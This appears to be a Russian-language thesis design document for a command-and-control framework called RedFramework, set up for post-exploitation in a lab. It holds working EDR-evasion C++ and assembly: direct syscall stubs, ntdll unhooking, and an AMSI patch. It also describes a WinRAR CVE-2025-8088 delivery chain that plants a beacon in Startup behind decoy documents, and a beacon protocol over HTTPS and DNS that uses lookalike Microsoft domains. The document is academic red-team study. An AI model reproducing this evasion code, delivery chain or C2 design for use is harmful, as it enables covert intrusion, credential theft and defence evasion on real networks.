# RedFramework — Архитектура C2 фреймворка

## Дипломная работа: Исследование методов постэксплуатации и обхода EDR

---

## 1. Общая архитектура

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                              OPERATOR (Оператор)                            │
│                           Web UI / CLI Console                              │
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                            C2 SERVER (TeamServer)                           │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────┐  ┌─────────────────────┐ │
│  │   REST API  │  │  Listeners  │  │  Database   │  │  Payload Generator  │ │
│  │  (FastAPI)  │  │ HTTP/HTTPS  │  │  (SQLite/   │  │  (Agent Builder)    │ │
│  │             │  │  DNS / SMB  │  │   Postgres) │  │                     │ │
│  └─────────────┘  └─────────────┘  └─────────────┘  └─────────────────────┘ │
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                    ┌─────────────────┼─────────────────┐
                    ▼                 ▼                 ▼
            ┌──────────────┐  ┌──────────────┐  ┌──────────────┐
            │   HTTPS C2   │  │   DNS C2     │  │   SMB C2     │
            │  (Malleable)  │  │  (Covert)   │  │  (Internal)  │
            └──────────────┘  └──────────────┘  └──────────────┘
                    │                 │                 │
                    └─────────────────┼─────────────────┘
                                      ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                              TARGET NETWORK                                  │
│                                                                             │
│  ┌───────────────┐    ┌───────────────┐    ┌───────────────┐               │
│  │   AGENT #1    │    │   AGENT #2    │    │   AGENT #3    │               │
│  │  (Workstation)│───▶│   (Server)    │───▶│     (DC)      │               │
│  │               │    │               │    │               │               │
│  │ - Recon       │    │ - PrivEsc     │    │ - DCSync      │               │
│  │ - Keylogger   │    │ - Lateral     │    │ - Golden Tick │               │
│  └───────────────┘    └───────────────┘    └───────────────┘               │
│                                                                             │
└─────────────────────────────────────────────────────────────────────────────┘
```

---

## 2. Компоненты системы

### 2.1 C2 Server (Python/Go)

```
server/
├── api/
│   ├── __init__.py
│   ├── main.py              # FastAPI приложение
│   ├── routes/
│   │   ├── agents.py        # CRUD для агентов
│   │   ├── tasks.py         # Управление задачами
│   │   ├── listeners.py     # Управление листенерами
│   │   └── payloads.py      # Генерация payload
│   └── models.py            # Pydantic модели
├── listeners/
│   ├── http_listener.py     # HTTPS listener
│   ├── dns_listener.py      # DNS tunneling
│   └── smb_listener.py      # SMB named pipes
├── database/
│   ├── db.py               # Подключение к БД
│   └── models.py           # SQLAlchemy модели
└── core/
    ├── crypto.py           # AES/ChaCha20 шифрование
    ├── encoder.py          # Base64, XOR, custom
    └── config.py           # Конфигурация
```

**Технологии:**
- Python 3.11+ / FastAPI
- SQLite (dev) / PostgreSQL (prod)
- WebSocket для real-time
- Docker для деплоя

---

### 2.2 Agent (Windows/Linux)

```
agent/
├── windows/
│   ├── agent.cpp           # Основной агент на C++
│   ├── syscalls.asm        # Direct syscalls (SysWhispers3)
│   ├── unhook.cpp          # Снятие хуков ntdll
│   ├── transport/
│   │   ├── http.cpp        # HTTPS коммуникация
│   │   ├── dns.cpp         # DNS tunneling
│   │   └── smb.cpp         # Named pipes
│   ├── modules/
│   │   ├── execute.cpp     # Выполнение команд
│   │   ├── inject.cpp      # Process injection
│   │   ├── token.cpp       # Token manipulation
│   │   └── screenshot.cpp  # Скриншоты
│   └── evasion/
│       ├── amsi_bypass.cpp # AMSI bypass
│       ├── etw_patch.cpp   # ETW patching
│       └── sandbox_detect.cpp
├── linux/
│   ├── agent.c             # Linux агент
│   └── modules/
└── loaders/
    ├── shellcode_loader.cpp
    ├── dll_loader.cpp
    └── pe_loader.cpp       # Reflective PE loading
```

**Особенности Windows Agent:**
- Direct Syscalls через SysWhispers3
- Unhooking ntdll.dll
- AMSI/ETW bypass
- Sleep obfuscation
- Jitter в beacon interval

---

### 2.3 Модули постэксплуатации

```
modules/
├── recon/                  # Разведка
│   ├── ad_enum.py         # AD enumeration (аналог BloodHound)
│   ├── network_scan.py    # Сканирование сети
│   ├── host_info.py       # Информация о хосте
│   └── shares_enum.py     # SMB shares
├── privesc/               # Повышение привилегий
│   ├── token_steal.py     # Token impersonation
│   ├── uac_bypass.py      # UAC bypass techniques
│   ├── potato.py          # Potato attacks
│   └── service_abuse.py   # Service misconfigurations
├── lateral/               # Латеральное движение
│   ├── psexec.py         # PsExec-like
│   ├── wmi_exec.py       # WMI execution
│   ├── dcom_exec.py      # DCOM execution
│   └── winrm_exec.py     # WinRM
├── exfil/                 # Эксфильтрация
│   ├── dns_exfil.py      # DNS tunneling
│   ├── http_exfil.py     # HTTP chunks
│   └── cloud_exfil.py    # Через облачные сервисы
└── persist/               # Персистентность
    ├── registry.py       # Registry keys
    ├── scheduled_task.py # Scheduled tasks
    ├── wmi_event.py      # WMI subscriptions
    └── com_hijack.py     # COM hijacking
```

---

### 2.4 AD Scanner (аналог PingCastle)

```
tools/ad-scanner/
├── scanner.py             # Основной сканер
├── checks/
│   ├── passwords.py       # Weak passwords, password spray
│   ├── delegation.py      # Unconstrained/Constrained delegation
│   ├── acl.py            # Dangerous ACLs
│   ├── kerberos.py       # Kerberoasting, AS-REP roasting
│   ├── trusts.py         # Forest/Domain trusts
│   ├── gpo.py            # GPO vulnerabilities
│   ├── certificates.py   # ADCS misconfigurations
│   └── obsolete.py       # Legacy protocols, outdated OS
├── collectors/
│   ├── ldap_collector.py # LDAP queries
│   ├── smb_collector.py  # SMB enumeration
│   └── rpc_collector.py  # RPC calls
└── reports/
    ├── html_report.py    # HTML отчёт
    └── json_export.py    # JSON для интеграции
```

**Проверки AD Scanner:**

| Категория | Проверки |
|-----------|----------|
| **Passwords** | Kerberoastable accounts, AS-REP roastable, weak passwords |
| **Delegation** | Unconstrained, Constrained, RBCD |
| **ACLs** | WriteDACL, GenericAll, GenericWrite на критичные объекты |
| **Kerberos** | Pre-auth disabled, DES/RC4 encryption |
| **ADCS** | ESC1-ESC8 vulnerabilities |
| **Trusts** | SID filtering, trust direction issues |
| **GPO** | Writable SYSVOL, GPO abuse paths |
| **Legacy** | SMBv1, LLMNR, NBT-NS, NTLMv1 |

---

### 2.5 CVE-2025-8088 Exploit (WinRAR Path Traversal)

```
exploits/cve-2025-8088/
├── generator.py          # Генератор вредоносного RAR
├── templates/
│   ├── resume.docx       # Фейковый документ-приманка
│   └── report.pdf
├── payloads/
│   ├── beacon.exe        # Agent payload
│   └── loader.dll        # DLL loader
└── README.md
```

**Механизм эксплуатации:**

```
1. Создание RAR архива с ADS (Alternate Data Streams)
   ┌─────────────────────────────────────────────┐
   │ resume.rar                                  │
   │ ├── resume.docx        (легитимный файл)   │
   │ └── resume.docx:hidden (ADS с payload)     │
   │     └── ..\..\..\..\AppData\Roaming\       │
   │         Microsoft\Windows\Start Menu\      │
   │         Programs\Startup\beacon.exe        │
   └─────────────────────────────────────────────┘

2. Жертва извлекает архив
   └── WinRAR <= 7.12 следует path traversal
       └── beacon.exe попадает в Startup

3. После перезагрузки
   └── beacon.exe автозапускается
       └── Reverse shell к C2 серверу
```

---

## 3. Техники обхода AV/EDR

### 3.1 Иерархия техник

```
┌─────────────────────────────────────────────────────────────────┐
│                      EVASION LAYERS                             │
├─────────────────────────────────────────────────────────────────┤
│ Layer 1: Delivery (Доставка)                                   │
│   - CVE-2025-8088 (WinRAR)                                     │
│   - Macro-free Office (DDE, OLE)                               │
│   - ISO/VHD containers                                         │
├─────────────────────────────────────────────────────────────────┤
│ Layer 2: Execution (Выполнение)                                │
│   - Living-off-the-Land (LOLBins)                              │
│   - Node.js / Python / PHP interpreters                        │
│   - DotNetToJScript                                            │
├─────────────────────────────────────────────────────────────────┤
│ Layer 3: In-Memory (В памяти)                                  │
│   - Direct Syscalls (SysWhispers3)                             │
│   - Unhooking ntdll.dll                                        │
│   - Module stomping                                            │
├─────────────────────────────────────────────────────────────────┤
│ Layer 4: Anti-Analysis                                         │
│   - AMSI bypass                                                │
│   - ETW patching                                               │
│   - Sandbox detection                                          │
├─────────────────────────────────────────────────────────────────┤
│ Layer 5: Communication (Связь)                                 │
│   - Domain fronting                                            │
│   - DNS over HTTPS                                             │
│   - Malleable C2 profiles                                      │
└─────────────────────────────────────────────────────────────────┘
```

### 3.2 Реализация Direct Syscalls

```cpp
// evasion/syscalls/syscalls.asm
// SysWhispers3 style

.code

NtAllocateVirtualMemory PROC
    mov r10, rcx
    mov eax, 18h        ; syscall number (Windows 10 21H2)
    syscall
    ret
NtAllocateVirtualMemory ENDP

NtWriteVirtualMemory PROC
    mov r10, rcx
    mov eax, 3Ah
    syscall
    ret
NtWriteVirtualMemory ENDP

NtCreateThreadEx PROC
    mov r10, rcx
    mov eax, 0C7h
    syscall
    ret
NtCreateThreadEx ENDP

END
```

### 3.3 Unhooking ntdll.dll

```cpp
// evasion/unhooking/unhook.cpp

void UnhookNtdll() {
    // 1. Map fresh ntdll from disk
    HANDLE hFile = CreateFileA("C:\\Windows\\System32\\ntdll.dll",
        GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);

    HANDLE hMapping = CreateFileMapping(hFile, NULL,
        PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);

    LPVOID pCleanNtdll = MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);

    // 2. Get hooked ntdll base
    HMODULE hHookedNtdll = GetModuleHandleA("ntdll.dll");

    // 3. Find .text section
    PIMAGE_DOS_HEADER pDosHdr = (PIMAGE_DOS_HEADER)hHookedNtdll;
    PIMAGE_NT_HEADERS pNtHdr = (PIMAGE_NT_HEADERS)((DWORD_PTR)hHookedNtdll + pDosHdr->e_lfanew);

    for (int i = 0; i < pNtHdr->FileHeader.NumberOfSections; i++) {
        PIMAGE_SECTION_HEADER pSecHdr = (PIMAGE_SECTION_HEADER)
            ((DWORD_PTR)IMAGE_FIRST_SECTION(pNtHdr) + (i * sizeof(IMAGE_SECTION_HEADER)));

        if (!strcmp((char*)pSecHdr->Name, ".text")) {
            // 4. Overwrite hooked .text with clean .text
            DWORD oldProtect;
            VirtualProtect(
                (LPVOID)((DWORD_PTR)hHookedNtdll + pSecHdr->VirtualAddress),
                pSecHdr->Misc.VirtualSize,
                PAGE_EXECUTE_READWRITE,
                &oldProtect
            );

            memcpy(
                (LPVOID)((DWORD_PTR)hHookedNtdll + pSecHdr->VirtualAddress),
                (LPVOID)((DWORD_PTR)pCleanNtdll + pSecHdr->VirtualAddress),
                pSecHdr->Misc.VirtualSize
            );

            VirtualProtect(
                (LPVOID)((DWORD_PTR)hHookedNtdll + pSecHdr->VirtualAddress),
                pSecHdr->Misc.VirtualSize,
                oldProtect,
                &oldProtect
            );
        }
    }

    // 5. Cleanup
    UnmapViewOfFile(pCleanNtdll);
    CloseHandle(hMapping);
    CloseHandle(hFile);
}
```

### 3.4 AMSI Bypass

```cpp
// evasion/amsi/amsi_bypass.cpp

void PatchAmsi() {
    // Patch AmsiScanBuffer to return AMSI_RESULT_CLEAN

    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) return;

    LPVOID pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) return;

    // xor eax, eax; ret (return 0 = AMSI_RESULT_CLEAN)
    BYTE patch[] = { 0x31, 0xC0, 0xC3 };

    DWORD oldProtect;
    VirtualProtect(pAmsiScanBuffer, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProtect);
    memcpy(pAmsiScanBuffer, patch, sizeof(patch));
    VirtualProtect(pAmsiScanBuffer, sizeof(patch), oldProtect, &oldProtect);
}
```

---

## 4. Протокол коммуникации C2

### 4.1 HTTPS Beacon

```
Agent → Server (Check-in):
POST /api/v1/beacon HTTP/1.1
Host: cdn.microsoft-updates.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/octet-stream

[AES-256-GCM encrypted]
{
    "agent_id": "a1b2c3d4",
    "hostname": "WORKSTATION01",
    "username": "CORP\\jsmith",
    "ip": "192.168.1.100",
    "os": "Windows 10 Pro 21H2",
    "integrity": "Medium",
    "timestamp": 1739631234
}

Server → Agent (Tasks):
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[AES-256-GCM encrypted]
{
    "tasks": [
        {
            "id": "task_001",
            "type": "shell",
            "command": "whoami /all"
        },
        {
            "id": "task_002",
            "type": "module",
            "name": "ad_enum",
            "args": {"target": "dc01.corp.local"}
        }
    ],
    "sleep": 30,
    "jitter": 20
}
```

### 4.2 DNS Beacon (Covert)

```
Agent → Server (через DNS TXT запросы):
nslookup -type=TXT a1b2c3d4.data.cdn-analytics.com

Ответ содержит base64 encoded команды:
a1b2c3d4.data.cdn-analytics.com  TXT  "c2hlbGwgd2hvYW1p"
                                       └── base64("shell whoami")

Результаты отправляются как DNS запросы:
abc123.result.a1b2c3d4.cdn-analytics.com
def456.result.a1b2c3d4.cdn-analytics.com
```

---

## 5. Roadmap разработки

### Фаза 1: Core (2 недели)
- [ ] C2 Server (FastAPI + SQLite)
- [ ] Базовый HTTP listener
- [ ] Простой агент (C++) с обратным shell
- [ ] Web UI (React/Vue)

### Фаза 2: Evasion (2 недели)
- [ ] Direct syscalls (SysWhispers3)
- [ ] Unhooking ntdll
- [ ] AMSI/ETW bypass
- [ ] Sleep obfuscation

### Фаза 3: Modules (2 недели)
- [ ] AD Scanner (LDAP enumeration)
- [ ] Process injection
- [ ] Token manipulation
- [ ] Lateral movement (WMI, SMB)

### Фаза 4: Delivery (1 неделя)
- [ ] CVE-2025-8088 generator
- [ ] Payload obfuscation
- [ ] Loader templates

### Фаза 5: Testing & Documentation (1 неделя)
- [ ] Тестирование против AV/EDR
- [ ] Документация для диплома
- [ ] Демо-видео

---

## 6. Тестовая среда

```
┌─────────────────────────────────────────────────────────────────┐
│                        LAB NETWORK                              │
│                                                                 │
│  ┌─────────────┐    ┌─────────────┐    ┌─────────────┐         │
│  │   Kali      │    │  Windows    │    │  Windows    │         │
│  │  (C2 Server)│    │    DC       │    │ Workstation │         │
│  │ 192.168.1.10│    │192.168.1.20 │    │192.168.1.30 │         │
│  └─────────────┘    └─────────────┘    └─────────────┘         │
│         │                  │                  │                 │
│         └──────────────────┴──────────────────┘                 │
│                    Internal Network                             │
│                     192.168.1.0/24                              │
└─────────────────────────────────────────────────────────────────┘

Конфигурация:
- Windows Server 2019 (DC) + Defender
- Windows 10 (Workstation) + различные EDR для тестов
- Kali Linux (Attacker/C2)
```

---

## 7. Список литературы для диплома

1. MITRE ATT&CK Framework - https://attack.mitre.org/
2. Red Team Operations with Cobalt Strike - Raphael Mudge
3. The Hacker Playbook 3 - Peter Kim
4. Windows Internals, Part 1 & 2 - Russinovich, Solomon
5. Practical Malware Analysis - Sikorski, Honig
6. CVE-2025-8088 Analysis - NVD/MITRE

---

*Автор: [Имя] | Дипломная работа 2026*
*Тема: Исследование методов постэксплуатации и обхода EDR*
